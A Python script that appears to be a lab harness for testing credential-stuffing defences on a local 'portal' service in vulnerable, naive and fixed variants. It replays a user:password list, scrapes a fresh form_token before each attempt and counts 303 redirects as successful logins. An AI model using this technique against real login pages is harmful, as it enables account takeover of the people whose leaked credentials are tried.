#!/usr/bin/python3 -I
import re, sys, urllib.parse, urllib.request as web
sys.excepthook = lambda kind, error, trace: sys.exit("stuff-portal.py: %s" % error)  # one line, never a stack trace
if len(sys.argv) != 3 or not re.fullmatch(r"[a-z0-9-]{1,64}/(vulnerable|naive|fixed)", sys.argv[1]): sys.exit("usage: stuff-portal.py <variant>/<mode> <user:password list>")
class Stay(web.HTTPRedirectHandler): redirect_request = lambda *args: None  # a 303 is the answer, not a page to follow
browser, login, hits = web.build_opener(web.ProxyHandler({}), Stay), "http://portal:3000/v/%s/login" % sys.argv[1], 0
for line in open(sys.argv[2], encoding="utf-8"):  # each pair once, with a fresh form_token, as a browser would
    user, _, secret = line.strip().partition(":")
    token = re.search(r'name="form_token" value="([0-9a-f]+)"', browser.open(login, timeout=10).read().decode())
    form = urllib.parse.urlencode({"customer": user, "secret": secret, "form_token": token[1] if token else ""})
    try: browser.open(login, form.encode(), timeout=10)
    except web.HTTPError as answer:
        if answer.code == 303: hits += 1; print("%s: 303 -> %s" % (user, answer.headers["Location"]))
print("%d hits" % hits if hits else "no match")
